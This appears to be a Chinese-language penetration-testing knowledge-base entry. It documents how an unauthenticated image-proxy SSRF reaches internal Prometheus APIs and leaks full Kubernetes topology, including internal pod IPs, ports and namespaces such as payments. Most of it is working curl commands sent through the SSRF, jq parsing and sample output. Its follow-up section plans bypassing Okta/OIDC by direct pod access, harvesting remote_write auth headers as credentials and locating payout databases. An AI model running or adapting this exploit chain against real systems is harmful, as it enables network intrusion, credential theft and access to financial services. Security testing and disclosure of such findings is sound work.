# Prometheus API 未授权（经 SSRF 出口）→ 全量 k8s 拓扑泄露

## 1. 漏洞本质

两套 Prometheus（生产 `prometheus.mt-prod.ue2.<brand>.pro`、运维 `prometheus.mt-ops.ue2.<brand>.pro`）
部署在 K8s 私有 ingress 上，**未挂任何认证**（无 basic auth / OAuth2 proxy / IP 白名单），
`/api/v1/*` 全部对集群内网匿名可读。

攻击链：
```
公网匿名 → SSRF（图片代理 /cdn/images/<任意hash>/?url=）→ 内网 Prometheus API → k8s 全量 pod IP:端口
```

## 2. 前置条件

- 已有可回显的内网 SSRF（本例为 Django 图片代理，见 KB
  `django-image-proxy-image-proxy-view-unauth-ssrf-md5-cache-ke`）；
- SSRF 所在网络能解析并访问 `prometheus.<cluster>.<env>.<brand>.pro`；
- 本机若有系统代理，必须 `curl --noproxy '*'`，否则 5xx/截断污染判定。

## 3. 复现步骤

```bash
H='https://<SSRF_HOST>'
P='/cdn/images/deadbeef/'          # hash 任意
PROM='http://prometheus.mt-prod.ue2.<brand>.pro'

# ① 阴性对照：不带 url → 出站不发生
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$H$P"
# => 404  (Image not found)

# ② 最轻量探活 + 版本指纹（205B）
curl -sS --noproxy '*' -G --data-urlencode "url=$PROM/api/v1/status/buildinfo" "$H$P"
# => 200 application/json, {"status":"success","data":{"version":"2.54.1",...}}

# ③ 全量 targets（核心泄露面，约 39MB / 1374 条）
curl -sS --noproxy '*' --max-time 120 -G \
  --data-urlencode "url=$PROM/api/v1/targets" "$H$P" -o targets.json
# => 200 application/json
#    .data.activeTargets = 1374

# ③b 只取当前 active 池（轻量口径，约 5.15MB / 957 条）
curl -sS --noproxy '*' --max-time 120 -G \
  --data-urlencode "url=$PROM/api/v1/targets?state=active" "$H$P" -o targets_active.json

# ④ scrape 配置（kubernetes_sd / relabel / remote_write）
curl -sS --noproxy '*' -G \
  --data-urlencode "url=$PROM/api/v1/status/config" "$H$P" -o prom_config.json
# => 200, data.yaml 内含 scrape_configs 全文

# ⑤ 跨集群：运维集群同样无鉴权
curl -sS --noproxy '*' -G \
  --data-urlencode "url=http://prometheus.mt-ops.ue2.<brand>.pro/api/v1/targets" "$H$P" -o targets_ops.json
# => 200, 约 10,153,362B

# ⑥ 用泄露的 pod IP:port 直连，绕过 443 ingress 认证层
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{content_type} %{size_download}\n' -G \
  --data-urlencode "url=http://10.3.64.118:8000/metrics" "$H$P"
# => 200 text/plain 126388
```

## 4. 解析 targets（jq）

```bash
jq -r '.data.activeTargets[]
  | [ .labels.__meta_kubernetes_namespace,
      .labels.__meta_kubernetes_pod_name,
      .labels.__meta_kubernetes_pod_ip,
      .labels.__meta_kubernetes_pod_container_port_number,
      .labels.job,
      .scrapeUrl ] | @tsv' targets.json | sort -u
```

- 被 drop 的 target：`.data.droppedTargets[].discoveredLabels`，字段相同。
- 按命名空间切片：
  `jq -r '.data.activeTargets[]|select(.labels.__meta_kubernetes_namespace=="mt-payments")|.scrapeUrl' targets.json`
- 大响应被截断时用 `?state=active&scrapePool=<job>` 分片，或改取
  `/api/v1/targets/metadata`（体积小、仍带 target 标识）。

## 5. 实际泄露内容（取样）

- mt-prod：1374 个 active target，命名空间含 `mt-payments`、`mt-admin`、
  `tiltrips-ledger`、`mt-data`、`mt-og`、`clickhouse`、`kafka`、`rabbitmq`、
  `nginx-ingress`；每条带 `pod_ip` + `container_port` + `scrapeUrl`。
- 示例 `10.3.64.118:8000/metrics`（payments）经 SSRF 直连 200 / 126KB。
- mt-ops（10.4.x 运维集群，公网此前不可达）：10.1MB targets，
  apiserver `10.4.33.246` / `10.4.74.207`、29 个节点，
  scrape 配置含 `pushgateway`、`prometheus-rds-exporter.monitoring.svc.cluster.local:9043`。
- `?state=active` 口径取样（2026-11-09）：957 条，首条 `job=kube-state-metrics`
  （10.3.82.160:8080/metrics），另有 `kubernetes-apiservers`
  （https://10.3.77.96:443/metrics、https://10.3.56.129:443/metrics）。

## 6. 判据

| 条件 | 结论 |
|---|---|
| 无 url → 404 | SSRF 对照成立，出站由 url 驱动 |
| `/api/v1/status/buildinfo` → 200 + `data.version` | 实例无鉴权 + 拿到精确版本（最轻量一步） |
| `/api/v1/status/flags` → 200 + `"status":"success"` | 该实例无鉴权 |
| `/api/v1/targets` → 200 且 `data.activeTargets` 非空、含 `__meta_kubernetes_pod_ip` | 拓扑泄露成立 |
| `/api/v1/status/config` → 200 且 `data.yaml` 含 `scrape_configs` | 抓取配置泄露成立 |
| 另一套集群域名同样返回 targets | 跨集群泄露（不只是单环境） |
| `http://<pod_ip>:<port>/metrics` → 200 | 可绕过 ingress 直连，泄露有实际利用价值 |

## 7. 后续可做的事

- 用 pod IP:端口地图找**未被 ingress 保护的**管理面（payments/admin/ledger/clickhouse/kafka 等）
  以绕过 Okta/OIDC 认证层；优先 8000/8080/9090/9000/5432/6379/5672 这类内部端口。
- `status/config` 的 `remote_write` 段常带目标地址与 auth headers —— 命中即记入凭据收割，
  但**不要向 remote_write 写数据**（会污染监控）。
- `/api/v1/label/<label>/values` 枚举 workload/pod/job 名，补全服务清单。
- 与 Kafka UI / 内部 OpenAPI 等面交叉，定位出款链路的服务与数据库。

## 8. 失败常见原因

1. 系统代理劫持 → 加 `--noproxy '*'`；
2. url 未编码，`&` 截断查询串 → 必须 `curl -G --data-urlencode`（`?state=active` 这种 query 也一样）；
3. Prometheus 前置了 OAuth2 proxy / basic auth → 返回 200 但是登录页/401，
   **不要记成泄露**，换另一套集群域名再试；
4. 大响应超时截断（5~39MB）→ 先落盘并放宽 `--max-time 60~120`，或用 scrapePool 分片；
5. `/api/v1/status/config` 在该版本被禁用 → 看 flags 的 `--web.enable-admin-api`，
   退到 `/api/v1/targets` 与 `/api/v1/status/buildinfo`；
6. 该 hash 已缓存旧内容 → 换随机 hash；
7. 内网 DNS 不通 → 先用内网 OpenAPI/健康检查确认网段与域名后缀。

## 9. 追加印证（2026-11-09｜finding_id=614）

- 同一生产实例，`/api/v1/status/buildinfo` → **200、205B**，
  `{"status":"success","data":{"version":"2.54.1",...}}`：buildinfo 同样免鉴权，
  是比 targets 更轻量的探活/版本指纹首选（不受响应体积与超时影响）。
- 同一实例，`/api/v1/targets?state=active` → **200、5,153,663B、activeTargets=957**。
- 与第③步「全量 39MB / 1374 条」的差异是**查询口径不同**（`?state=active`
  只回当前 active 池，且不同时刻池内容会变化），不是两台实例、也不是两次数据矛盾；
  做体积/条数对比时必须固定 query 与时间窗。
- 响应 >5MB 时容易撞代理/网关超时 → `--max-time 60~120` + 直接 `-o` 落盘。
